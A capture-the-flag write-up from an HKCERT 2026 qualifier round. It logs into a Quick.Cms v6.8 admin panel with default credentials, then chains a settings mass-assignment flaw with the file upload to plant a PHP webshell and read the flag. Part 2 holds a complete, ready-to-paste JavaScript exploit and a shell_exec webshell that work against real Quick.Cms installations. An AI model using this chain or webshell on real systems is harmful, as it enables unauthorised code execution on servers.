

> [!note] Disclaimer
> This is part of the HKCERT 2026 Qualifier Round
>Solver: KZephr

------
## Part 1: Login As Admin
The system must be using something to host the website for the Upcoming Events... Try to gain access to it!

The challenge is located at the top-left corner of the room, on the right side of the map.

![alt text](image/writeup-1-location.png)
*Figure 1: Challenge location in the room.*

After loading in, we can see 2 posters of an event. To start, I got the idea from my teammate that we can get a devtool into the game. I used dnSpy (https://github.com/dnSpyEx/dnSpy) to do all the modding for this game.

In `CTFGame.Webview.dll` there is a class `UwbWebviewEngine.Configure` that hard-codes the line `client.remoteDebugging = false`. So we edit it to `true`. This turns on Chromium's remote debugging for the in-game browser. After that we grab our debugging token via

```
http://127.0.0.1:[port]/json/list
```

It will print a bunch of lines but we only care about the last one:

```
"webSocketDebuggerUrl": "ws://127.0.0.1:[port]/devtools/page/[token]"
```

Now we can take that token and open our devtool via

```
http://127.0.0.1:[port]/devtools/inspector.html?ws=127.0.0.1:[port]/devtools/page/[token]
```

![alt text](image/writeup-1-frontpage.png)
*Figure 2: The Upcoming Events front page, opened through DevTools.*

After opening it in the browser, we're greeted with the same posters we saw in the game. On one of the posters there's a QR code that links to a YouTube channel: https://www.youtube.com/@404-unauthorized. The channel itself has no videos or profile picture, but in the channel description there's an email:

```
email: contextgrave-admin@chal.sh
```

Since this challenge wants us to log in as admin, there must be a login page hidden somewhere. My first guess was to look for `admin.php` and other common paths using:

```
for (const p of ['admin.php','admin/','database/','files/','files/backup/','robots.txt','install/','_office/','config.php','database/config.php']) {
  const r = await fetch(p, {redirect:'manual'});
  const t = r.type === 'opaqueredirect' ? '' : await r.text();
  console.log(p, '->', r.status || 'REDIRECT', t.length, 'bytes |', t.slice(0,120).replace(/\s+/g,' '));
}
```

The 2 that returned 200 were `admin.php` and `files/`.

![alt text](image/writeup-1-paths.png)
![[Backup/WriteUps/HKCERT/final_submitted/image/writeup-1-paths.png|386]]
*Figure 3: Path discovery results.*

From the page's HTML we can see the site is running Quick.Cms (the `generator` meta says v6.8, and the admin login footer reads v6.8.1). I ignored this at first, but it turned out to be a lot more relevant later when I started looking for RCE. For now we just want the login page, so I head to `admin.php` with:

```
location.href = '/admin.php'
```

![alt text](image/writeup-1-adminlogin.png)
*Figure 4: Quick.Cms admin login page.*

This is where the email from earlier becomes relevant. We don't know the password yet, so I tried the default Quick.Cms admin password, `admin`:

```
email: contextgrave-admin@chal.sh
password: admin
```

Which surprisingly worked on the first try (even though this would be the last thing that ever worked on the first try throughout the entire comp).

![alt text](image/writeup-1-dashboard.png)
*Figure 5: Admin dashboard after logging in.*

After exploring the different tabs I head into the `Pages` tab. There we can open the Upcoming Events page and find the flag.

![alt text](image/writeup-1-flag.png)
*Figure 6: Flag hidden in the Upcoming Events page.*

```
hkcert26{L0gg3d_1n_as_Adm1n!_e79571331aaac7fa7d7a47426b9561ff}
```

-------
## Part 2: Attack the CMS
Continuing from previous challenge "Login As Admin". We are first presented with a homepage for Open Solution. After poking around, I noticed that we can't access outside links (e.g. go to support, see plugin extensions etc.) and that there are 3 possible forms of input:
1. Add Page
2. Add Slides
3. Add Language pack

Judging from the achievement description I assume we need to some how get RCE or access the data base. My first initial idea was the Quick.Cms language pack authenticate exploit (CVE-2020-35754) and XSS (which did work but not the right exploit, I initially thought the thing might automatically give you an achievement). 

However, when I was testing the XSS exploit I tested the "Add Page" upload file feature. I found that: 
- Most file type such as: `.php`, `.phar`, `.phtml`. `.php5`, `.htaccess` were block and let to an upload failure ( all rejected with "Incorrect extension")
- While files with obfuscating type ending with `.png` such as: `shell.php.png`uploaded fine, but it just gets served as a static image, so it never executes.
This test might not be much but it shows that there maybe a configure that is blocking the site from accepting certain type of upload or perhaps and **extension allowlist**.

### Checking the source
So instead of working blind, I decided to download the source code for Quick.Cms V6.8 from it's site to see if there are anything we are missing. 

I found the filter in `core/libraries/file-jobs.php`:

```php
public function checkCorrectFile( $sName, $sSearch = 'jpg|jpeg|png|gif' ){
    return preg_match( '/('.$sSearch.')/i', $this->getExtOfFile( $sName ) );
}
```

It just regex-matches the file's extension against a pipe-separated list. And `uploadFile()` in `core/files-admin.php` runs the uploaded name through that check against two config values before writing anything:

```php
if( $oIJ->checkCorrectFile( $sFileName, $config['allowed_not_image_extensions'] )
 || $oIJ->checkCorrectFile( $sFileName, $config['allowed_image_extensions'] ) ){
    $sFileNameNew = $oIJ->checkIsFile( $sFileName, 'files/' );
    if( ... || file_put_contents( 'files/'.$sFileNameNew, file_get_contents( "php://input" ) ) ){
        // ... "success"
```

So the entire logic is checking whether the extension match one of two allowlists pulled from `$config`? And by default those are:

```php
$config['allowed_image_extensions']     = 'jpg|jpeg|gif|png|webp';
$config['allowed_not_image_extensions'] = 'pdf|swf|doc|txt|xls|ppt|rtf|odt|ods|odp|rar|zip|7z|bz2|tar|gz|tgz|arj|docx';
```

`php` isn't in either list, which is why every webshell I'd tried bounced. But look at what happens the instant the extension does pass `uploadFile()` drops straight into:

```php
file_put_contents( 'files/'.$sFileNameNew, file_get_contents( "php://input" ) )
```

It writes my raw request body to `files/<name>` under a name I control with no check on the contents. Put a `.php` name on it and Apache runs it. The whole thing comes down to the two allowlists. So the entire challenge becomes whether an admin change `allowed_not_image_extensions`?

### config.php 

Quick.Cms keeps all of its settings as plain PHP in `database/config.php`, one assignment per line:

```php
$config['allowed_not_image_extensions'] = 'pdf|swf|...';
```

That file is `require`d at the top of both `admin.php` and `index.php`, so whatever's in it is re-read on every request. Which means if I can change that one line, the next upload will use the new allowlist.

The only thing that writes to `config.php` is the Settings page, and the way it does it is the actual bug. From `templates/admin/settings.php`:

```php
if( isset( $_POST['sOption'] ) ){
    checkCsrfToken();
    unset( $_POST['login_email'], $_POST['login_pass'] );
    // ...
    saveVariables( $_POST, $config['dir_database'].'config.php' );
}
```

The important detail is that it hands the **entire `$_POST`** to `saveVariables()` not a whitelisted set of fields. That function (in `core/common-admin.php`) reads `config.php` line by line and, for every key I submitted, rewrites the matching assignment:

```php
foreach( $aForm as $sKey => $sValue ){
    if( preg_match( '/'.$sVariable."\['".$sKey."'\] = /", $aFile[$i] ) && strstr( $aFile[$i], '=' ) ){
        $sValue = changeSpecialChars( trim( str_replace(
            Array( '\\', '"', "\n", "\r" ),
            Array( '&#92;', '&quot;', '\n', '' ), $sValue ) ) );
        $aFile[$i] = "\$".$sVariable."['".$sKey."'] = \"".$sValue."\"".$mEndOfLine;
    }
}
```

The settings UI only renders a handful of fields (email, password, start page), but `saveVariables()` will overwrite any existing `$config['...']` line as long as I send a POST key with that exact name. And nothing stops me from POSTing my own `allowed_not_image_extensions` field straight to the settings endpoint.
### Putting the exploit together
After hours of failing we finally have an actual plan (yay): 

```
POST allowed_not_image_extensions=php  ->  rewrites database/config.php
  ->  next request re-reads config with php now allowed
  ->  upload a .php webshell via ajax-files-upload
  ->  RCE as apache
```

My first attempt set the value to a nice full list with`php|phtml|phar`. The save went through cleanly, but the upload still came back "Incorrect extension". The culprit is that `changeSpecialChars` call in the snippet above: it HTML-encodes special characters in the value, and that includes the pipe `|`. So `php|phtml|phar` in `config.php` looks something like `php&#124;phtml&#124;phar`. Now there's no OR anymore since it's one long literal string so`.php` matches nothing.

The fix is to overwrite it with a **single** extension:

```
allowed_not_image_extensions=php
```

Now `checkCorrectFile` builds the regex `/(php)/i`, and `.php` finally matches. (I figured this out the hard way unfortunately)

With `php` allowed, the upload endpoint does the rest for us. `GET /admin.php?p=ajax-files-upload&sFileName=<name>` -> `uploadFile()` now passes the extension check and writes the raw `php://input` body to `files/<name>`. Opening `/files/<name>` executes it, and we get RCE as `apache`.

Paste this in the console `/admin.php?p=settings` (Might have to run it 2 times since the first run can fire the upload before the settings change is saved)

```
(async () => {
  const D = h => new DOMParser().parseFromString(h,'text/html');
  let tok = document.querySelector('[name=sCsrfToken]')?.value
         || D(await (await fetch('/admin.php?p=settings',{credentials:'same-origin'})).text()).querySelector('[name=sCsrfToken]')?.value;
  let fd = new FormData(); fd.set('sCsrfToken',tok); fd.set('allowed_not_image_extensions','php'); fd.set('sOption','save');
  await fetch('/admin.php?p=settings',{method:'POST',body:fd,credentials:'same-origin',redirect:'manual'});
  const n = 'w'+Date.now()+'.php';
  await fetch('/admin.php?p=ajax-files-upload&sFileName='+n,{method:'POST',credentials:'same-origin',body:'<?php echo shell_exec($_GET["c"]);'});

  // raw() returns the string; run() pretty-prints it (newlines render)
  window.raw = async c => (await (await fetch('/files/'+n+'?c='+encodeURIComponent(c),{credentials:'same-origin'})).text());
  window.run = async c => { console.log(await window.raw(c)); };

  console.log('shell ready ->', n);
  await run('id');
})();
```
![alt text](image/writeup-2-getshell.png)
*Figure 7: Webshell uploaded and `id` confirming RCE as apache.*

We test the shell by listing the web root and the filesystem root:
```
await run("ls -la / ..;")
```

![alt text](image/writeup-2-filelist.png)
*Figure 8: Directory listing; `local.txt` sits at the filesystem root.*

The file that stood out was `/local.txt` which we have read permission on, so we cat it out:
```
await run('cat /local.txt')
```

![alt text](image/writeup-2-flag.png)
*Figure 9: Reading the flag.*

And we got the flag
```
hkcert26{3xpl0it1ng_RCE_0_D4y_e4cf60a833d12a250123be84e8a925cf}
```

## Summary
```
Login as admin (default cred)
  -> Settings overwrites allowed_not_image_extensions = php
  -> upload a PHP webshell via ajax-files-upload
  -> RCE as apache
  -> cat /local.txt
```
